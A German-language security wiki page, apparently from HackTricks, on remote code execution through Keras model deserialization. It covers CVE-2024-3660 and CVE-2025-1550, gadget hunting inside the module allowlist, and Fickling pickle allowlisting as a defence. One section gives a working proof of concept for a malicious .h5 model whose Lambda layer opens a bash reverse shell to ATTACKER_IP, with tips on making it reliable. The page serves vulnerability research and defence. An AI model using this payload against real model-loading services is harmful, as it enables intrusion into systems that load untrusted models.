# <span class="translation-source-anchor" id="keras-model-deserialization-rce-and-gadget-hunting"></span>RCE durch Deserialisierung von Keras-Modellen und Gadget-Suche

{{#include ../banners/hacktricks-training.md}}

Diese Seite fasst praktische Exploitation-Techniken gegen die Deserialisierungspipeline von Keras-Modellen zusammen, erläutert die Interna des nativen .keras-Formats und dessen Angriffsfläche und stellt Forschenden ein Toolkit zur Suche nach Schwachstellen in Modelldateien (MFVs) und Gadgets nach einem Fix bereit.

## <span class="translation-source-anchor" id="keras-model-format-internals"></span>Interna des .keras-Modellformats

Eine .keras-Datei ist ein ZIP-Archiv und enthält mindestens:<sup>[[1]](#references)</sup>
- metadata.json – allgemeine Informationen (z. B. die Keras-Version)
- config.json – Modellarchitektur (primäre Angriffsfläche)
- model.weights.h5 – Gewichte im HDF5-Format

config.json steuert die rekursive Deserialisierung: Keras importiert Module, löst Klassen und Funktionen auf und rekonstruiert Layer und Objekte aus vom Angreifer kontrollierten Dictionaries.<sup>[[1]](#references)</sup>

Beispielausschnitt für ein Dense-Layer-Objekt:

```json
{
  "module": "keras.layers",
  "class_name": "Dense",
  "config": {
    "units": 64,
    "activation": {
      "module": "keras.activations",
      "class_name": "relu"
    },
    "kernel_initializer": {
      "module": "keras.initializers",
      "class_name": "GlorotUniform"
    }
  }
}
```

Bei der Deserialisierung erfolgen:<sup>[[1]](#references)</sup>
- Import von Modulen und Auflösung von Symbolen anhand der Schlüssel module/class_name
- Aufruf von from_config(...) oder des Konstruktors mit vom Angreifer kontrollierten kwargs
- Rekursion in verschachtelte Objekte (Aktivierungsfunktionen, Initialisierer, Constraints usw.)

Historisch bot dies einem Angreifer, der config.json erstellt, drei Angriffsmöglichkeiten:<sup>[[1]](#references)</sup>
- Kontrolle darüber, welche Module importiert werden
- Kontrolle darüber, welche Klassen/Funktionen aufgelöst werden
- Kontrolle über die an Konstruktoren/from_config übergebenen kwargs

## <span class="translation-source-anchor" id="cve-2024-3660--lambda-layer-bytecode-rce"></span>CVE-2024-3660 – RCE durch Bytecode in Lambda-Layern

Ursache:
- Bei der Deserialisierung älterer Lambda-Objekte wurde aus vom Angreifer kontrolliertem, serialisiertem Code eine Python-Funktion rekonstruiert: `func_load()` dekodiert die Base64-Nutzlast, ruft `marshal.loads()` auf und erstellt ein `FunctionType`. Der Bytecode der resultierenden Funktion wird ausgeführt, wenn die Lambda-Funktion aufgerufen wird. Betroffene Loader vor Version 2.13 setzten bei älteren Formaten keine Prüfungen im Safe-Modus durch.<sup>[[3]](#references)[[16]](#references)[[17]](#references)[[18]](#references)</sup>

In einem nativen Keras-v3-Archiv wird die Lambda-Funktion als `__lambda__`-Objekt dargestellt, dessen Feld `code` den Base64-kodierten, serialisierten Code enthält:<sup>[[17]](#references)[[18]](#references)</sup>

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "exploit_lambda",
    "function": {
      "class_name": "__lambda__",
      "config": {
        "code": "<base64(marshal.dumps(function.__code__))>",
        "defaults": null,
        "closure": null
      }
    }
  }
}
```

Mitigation:
- Keras erzwingt beim nativen Keras-v3-Format standardmäßig `safe_mode=True`. Serialisierte Python-Lambdas in `Lambda` werden blockiert, sofern Nutzer nicht ausdrücklich mit `safe_mode=False` darauf verzichten. Dieser Schutz gilt für ältere Formate nicht in gleicher Weise.<sup>[[1]](#references)[[16]](#references)[[17]](#references)</sup>

Notes:
- Bei älteren Formaten (älteren HDF5-Speicherständen) oder älteren Codebasen werden moderne Prüfungen möglicherweise nicht erzwungen. Daher können Angriffe durch ein „Downgrade“ weiterhin funktionieren, wenn Opfer ältere Loader verwenden.

## <span class="translation-source-anchor" id="cve-2025-1550--arbitrary-module-import-in-keras-30038x"></span>CVE-2025-1550 – Beliebiger Modulimport in Keras 3.0.0–3.8.x

Ursache:
- `_retrieve_class_or_fn` verwendete `importlib.import_module(module)` für vom Angreifer kontrollierte Modulzeichenfolgen aus `config.json`.
- Auswirkung: Ein präpariertes `.keras`-Archiv konnte `Model.load_model()` dazu veranlassen, vom Angreifer ausgewählte Python-Module und -Funktionen zu importieren, einschließlich Nebenwirkungen beim Import und vom Angreifer kontrollierten Argumenten – selbst bei `safe_mode=True`.<sup>[[1]](#references)[[4]](#references)</sup>

Exploit-Idee:

```json
{
  "module": "maliciouspkg",
  "class_name": "Danger",
  "config": {"arg": "val"}
}
```

Sicherheitsverbesserungen (Keras ≥ 3.9):<sup>[[1]](#references)[[2]](#references)</sup>
- Modul-Allowlist: Importe sind auf Module des offiziellen Ökosystems beschränkt: keras, keras_hub, keras_cv, keras_nlp
- Sicherheitsmodus standardmäßig aktiviert: safe_mode=True verhindert das unsichere Laden serialisierter Lambda-Funktionen
- Einfache Typprüfung: Deserialisierte Objekte müssen den erwarteten Typen entsprechen

## <span class="translation-source-anchor" id="practical-exploitation-tensorflow-keras-hdf5-h5-lambda-rce"></span>Praktischer Exploit: RCE über Lambda in TensorFlow-Keras-HDF5-Dateien (.h5)

Ältere TensorFlow-Keras-Bereitstellungen akzeptieren möglicherweise weiterhin HDF5-Modelldateien (`.h5`). Wenn ein Angreifer ein Modell hochladen kann, das der Server später lädt oder für Inferenz verwendet, kann ein anfälliger Loader eine Lambda-Ebene deserialisieren, die vom Angreifer kontrollierten Python-Code enthält, der anschließend im Modell-Workflow der Anwendung ausgeführt werden kann.<sup>[[3]](#references)[[7]](#references)[[16]](#references)</sup>

Minimales PoC zum Erstellen einer schädlichen .h5-Datei, deren Lambda eine Reverse Shell ausführt, wenn das Ziel das Modell aufruft:

```python
import tensorflow as tf

def exploit(x):
    import os
    os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'")
    return x

m = tf.keras.Sequential()
m.add(tf.keras.layers.Input(shape=(64,)))
m.add(tf.keras.layers.Lambda(exploit))
m.compile()
m.save("exploit.h5")  # legacy HDF5 container
```

Hinweise und Tipps zur Zuverlässigkeit:
- Die Triggerpunkte unterscheiden sich je nach Format und Workflow; im referenzierten Bericht wurde beobachtet, dass die Payload während der Vorhersage zweimal ausgeführt wurde. Gehen Sie davon aus, dass Nebenwirkungen wiederholt auftreten können, und gestalten Sie Payloads idempotent.<sup>[[7]](#references)</sup>
- Versionen festlegen: Stimmen Sie die Versionen von TF/Keras/Python auf das Zielsystem ab, um Serialisierungsfehler zu vermeiden. Erstellen Sie beispielsweise Artefakte mit Python 3.8 und TensorFlow 2.13.1, wenn das Ziel diese Versionen verwendet.<sup>[[7]](#references)</sup>
- Schnelle Reproduktion der Umgebung:

```dockerfile
FROM python:3.8-slim
RUN pip install tensorflow-cpu==2.13.1
```

- Validierung: Eine harmlose Payload wie os.system("ping -c 1 YOUR_IP") hilft, die Ausführung zu bestätigen (z. B. ICMP mit tcpdump beobachten), bevor Sie zu einer Reverse Shell wechseln.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="post-fix-gadget-surface-inside-allowlist"></span>Gadget-Angriffsfläche nach dem Fix innerhalb der Allowlist

Auch bei aktivierter Keras-Modul-Allowlist und im Sicherheitsmodus können zugelassene aufrufbare Objekte Nebenwirkungen verursachen. Beispielsweise lädt `keras.utils.get_file` eine URL herunter und speichert sie am konfigurierten Cache-Speicherort – damit ist die Funktion ein möglicher Ansatzpunkt für eine Gadget-Analyse.<sup>[[1]](#references)[[19]](#references)</sup>

Mögliche Lambda-Konfiguration (Signatur des Aufrufs in einem kontrollierten Test überprüfen):

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "dl",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/artifact.bin",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}
```

Wichtige Einschränkung:
- `Lambda.call()` übergibt stets die Modelleingabe als erstes Positionsargument und die konfigurierten `arguments` als Schlüsselwortargumente. Bei `get_file` wird dieser Positionswert `fname` zugewiesen; eine Nichtübereinstimmung zwischen Tensor und Pfad kann dazu führen, dass dieser Kandidat bereits vor dem Download fehlschlägt. Es handelt sich also nicht um ein garantiert funktionierendes Gadget.<sup>[[1]](#references)[[16]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="ml-pickle-import-allowlisting-for-aiml-models-fickling"></span>ML-Pickle-Import-Allowlisting für KI-/ML-Modelle (Fickling)

Viele KI-/ML-Modellformate (PyTorch `.pt`/`.pth`/`.ckpt`, joblib-/scikit-learn-Artefakte und andere Python-native Formate) enthalten Python-Pickle-Daten. Der oben beschriebene Legacy-Keras-Lambda-Pfad verwendet stattdessen marshalierten Funktionsbytecode und stellt daher ein separates Deserialisierungsrisiko dar. Pickle-OpCodes können während der Deserialisierung vom Angreifer kontrolliertes Verhalten auslösen, einschließlich Modellmanipulation oder RCE. Einfache Scanner können neuartige oder nicht aufgeführte gefährliche Importe übersehen.<sup>[[7]](#references)[[8]](#references)[[14]](#references)[[18]](#references)</sup>

Eine praktikable, standardmäßig verweigernde Schutzmaßnahme besteht darin, Pythons Pickle-Deserialisierer abzufangen und beim Unpickling nur eine geprüfte Auswahl harmloser ML-bezogener Importe zuzulassen. Trail of Bits’ Fickling setzt diese Richtlinie um und bietet eine kuratierte Allowlist für ML-Importe, die anhand Tausender öffentlicher Hugging-Face-Pickles erstellt wurde.<sup>[[8]](#references)[[13]](#references)</sup>

Sicherheitsmodell für „sichere“ Importe (aus Forschung und Praxis abgeleitete Grundsätze): Von einem Pickle verwendete importierte Symbole müssen gleichzeitig:<sup>[[8]](#references)</sup>
- Keinen Code ausführen und keine Ausführung auslösen (keine kompilierten oder Quellcodeobjekte, keine Shell-Befehle, Hooks usw.)
- Keine beliebigen Attribute oder Elemente abrufen oder festlegen
- Keine anderen Python-Objekte aus der Pickle-VM importieren oder Referenzen darauf beziehen
- Keine sekundären Deserialisierer auslösen (z. B. marshal, verschachteltes Pickle), auch nicht indirekt

Aktivieren Sie die Schutzmaßnahmen von Fickling so früh wie möglich beim Prozessstart, damit alle von Frameworks durchgeführten Pickle-Ladevorgänge (torch.load, joblib.load usw.) geprüft werden:<sup>[[9]](#references)</sup>

```python
import fickling
# Sets global hooks on the stdlib pickle module
fickling.hook.activate_safe_ml_environment()
```

Betriebshinweise:
- Bei Bedarf können Sie die Hooks vorübergehend deaktivieren und wieder aktivieren:<sup>[[9]](#references)</sup>

```python
fickling.hook.deactivate_safe_ml_environment()
# ... load fully trusted files only ...
fickling.hook.activate_safe_ml_environment()
```

- Falls ein bekanntermaßen zuverlässiges Modell blockiert wird, erweitern Sie nach Prüfung der Symbole die Allowlist für Ihre Umgebung:<sup>[[9]](#references)</sup>

```python
fickling.hook.activate_safe_ml_environment(also_allow=[
    "package.subpackage.safe_symbol",
    "another.safe.import",
])
```

- Fickling bietet außerdem allgemeine Laufzeitprüfungen, falls Sie eine differenziertere Kontrolle wünschen:<sup>[[9]](#references)</sup>
  - fickling.always_check_safety() erzwingt Prüfungen für alle Aufrufe von pickle.load()
  - with fickling.check_safety(): für eine auf einen bestimmten Bereich beschränkte Durchsetzung
  - fickling.load(path) / fickling.is_likely_safe(path) für Einzelprüfungen

- Bevorzugen Sie nach Möglichkeit Modellformate ohne Pickle (z. B. SafeTensors).<sup>[[15]](#references)</sup> Wenn Sie Pickle akzeptieren müssen, führen Sie Loader mit möglichst geringen Berechtigungen und ohne ausgehende Netzwerkverbindungen aus und setzen Sie die Allowlist durch.

Diese Allowlist-zuerst-Strategie blockiert nachweislich gängige Exploit-Pfade über ML-Pickles und gewährleistet gleichzeitig eine hohe Kompatibilität. Im Benchmark von ToB erkannte Fickling 100 % der synthetischen Schad-Dateien und ließ etwa 99 % der sauberen Dateien aus führenden Hugging-Face-Repositories zu.<sup>[[8]](#references)[[10]](#references)</sup>


## <span class="translation-source-anchor" id="researcher-toolkit"></span>Toolkit für Forschende

1) Systematische Gadget-Erkennung in zugelassenen Modulen

Mögliche aufrufbare Funktionen in keras, keras_nlp, keras_cv und keras_hub auflisten und diejenigen mit Datei-/Netzwerk-/Prozess-/Umgebungsvariablen-Nebenwirkungen priorisieren.<sup>[[1]](#references)</sup>

<details>
<summary>Potenziell gefährliche aufrufbare Funktionen in allowlisteten Keras-Modulen auflisten</summary>

```python
import importlib, inspect, pkgutil

ALLOWLIST = ["keras", "keras_nlp", "keras_cv", "keras_hub"]

seen = set()

def iter_modules(mod):
    if not hasattr(mod, "__path__"):
        return
    for m in pkgutil.walk_packages(mod.__path__, mod.__name__ + "."):
        yield m.name

candidates = []
for root in ALLOWLIST:
    try:
        r = importlib.import_module(root)
    except Exception:
        continue
    for name in iter_modules(r):
        if name in seen:
            continue
        seen.add(name)
        try:
            m = importlib.import_module(name)
        except Exception:
            continue
        for n, obj in inspect.getmembers(m):
            if inspect.isfunction(obj) or inspect.isclass(obj):
                sig = None
                try:
                    sig = str(inspect.signature(obj))
                except Exception:
                    pass
                doc = (inspect.getdoc(obj) or "").lower()
                text = f"{name}.{n} {sig} :: {doc}"
                # Heuristics: look for I/O or network-ish hints
                if any(x in doc for x in ["download", "file", "path", "open", "url", "http", "socket", "env", "process", "spawn", "exec"]):
                    candidates.append(text)

print("\n".join(sorted(candidates)[:200]))
```

</details>

2) Direkte Deserialisierungstests (kein .keras-Archiv erforderlich)

Gezielt erstellte Dictionaries direkt an Keras-Deserialisierer übergeben, um herauszufinden, welche Parameter akzeptiert werden, und Nebenwirkungen zu beobachten.<sup>[[1]](#references)</sup>

```python
import keras

cfg = {
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "probe",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/x",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}

layer = keras.saving.deserialize_keras_object(cfg, safe_mode=True)  # Observe behavior
```

3) Versionsübergreifende Tests und Formate

Keras gibt es in mehreren Codebasen und Entwicklungsphasen mit unterschiedlichen Schutzmaßnahmen und Formaten:<sup>[[1]](#references)</sup>
- In TensorFlow integriertes Keras: tensorflow/python/keras (veraltet, soll entfernt werden)
- tf-keras: wird separat gepflegt
- Keras 3 mit mehreren Backends (offiziell): führte das native .keras-Format ein

Tests über verschiedene Codebasen und Formate hinweg wiederholen (.keras im Vergleich zu Legacy-HDF5), um Regressionen oder fehlende Schutzmaßnahmen aufzudecken.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Schwachstellen bei der Deserialisierung von Keras-Modellen aufspüren (huntr-Blog)](https://blog.huntr.com/hunting-vulnerabilities-in-keras-model-deserialization)
- [2] [Keras-PR #20751 – Prüfungen für die Serialisierung hinzugefügt](https://github.com/keras-team/keras/pull/20751)
- [3] [CVE-2024-3660 – RCE durch Deserialisierung von Keras-Lambda](https://nvd.nist.gov/vuln/detail/CVE-2024-3660)
- [4] [CVE-2025-1550 – Beliebiger Modulimport in Keras (≤ 3.8)](https://nvd.nist.gov/vuln/detail/CVE-2025-1550)
- [5] [huntr-Bericht – beliebiger Import Nr. 1](https://huntr.com/bounties/135d5dcd-f05f-439f-8d8f-b21fdf171f3e)
- [6] [huntr-Bericht – beliebiger Import Nr. 2](https://huntr.com/bounties/6fcca09c-8c98-4bc5-b32c-e883ab3e4ae3)
- [7] [HTB Artificial – TensorFlow-.h5-Lambda-RCE bis zu Root-Rechten](https://0xdf.gitlab.io/2025/10/25/htb-artificial.html)
- [8] [Trail-of-Bits-Blog – Ficklings neuer Scanner für AI/ML-Pickle-Dateien](https://blog.trailofbits.com/2025/09/16/ficklings-new-ai/ml-pickle-file-scanner/)
- [9] [Fickling – AI/ML-Umgebungen absichern (README)](https://github.com/trailofbits/fickling#securing-aiml-environments)
- [10] [Benchmark-Korpus für das Scannen von Pickle-Dateien mit Fickling](https://github.com/trailofbits/fickling/tree/master/pickle_scanning_benchmark)
- [11] [Picklescan](https://github.com/mmaitre314/picklescan)
- [12] [ModelScan](https://github.com/protectai/modelscan)
- [13] [model-unpickler](https://github.com/goeckslab/model-unpickler)
- [14] [Hintergrund zu Sleepy-Pickle-Angriffen](https://blog.trailofbits.com/2024/06/11/exploiting-ml-models-with-pickle-file-attacks-part-1/)
- [15] [SafeTensors-Projekt](https://github.com/safetensors/safetensors)
- [16] [CERT/CC VU#253266 – Keras-Lambda-Ebenen ermöglichen die Einschleusung beliebigen Codes](https://kb.cert.org/vuls/id/253266)
- [17] [Quellcode der Keras-Lambda-Ebene (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/layers/core/lambda_layer.py)
- [18] [Quellcode der Keras-Python-Hilfsprogramme (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/utils/python_utils.py)
- [19] [Keras-API `get_file`](https://keras.io/api/utils/python_utils/#get_file-function)

{{#include ../banners/hacktricks-training.md}}
